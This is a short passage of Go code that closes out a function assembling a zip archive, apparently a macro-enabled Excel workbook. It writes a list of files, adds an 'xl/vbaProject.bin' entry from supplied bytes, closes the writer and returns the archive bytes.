	for _, f := range files {
		if err := addZipFile(zw, f.name, []byte(f.data)); err != nil {
			return nil, err
		}
	}
	if err := addZipFile(zw, "xl/vbaProject.bin", vbaBin); err != nil {
		return nil, err
	}
	if err := zw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}
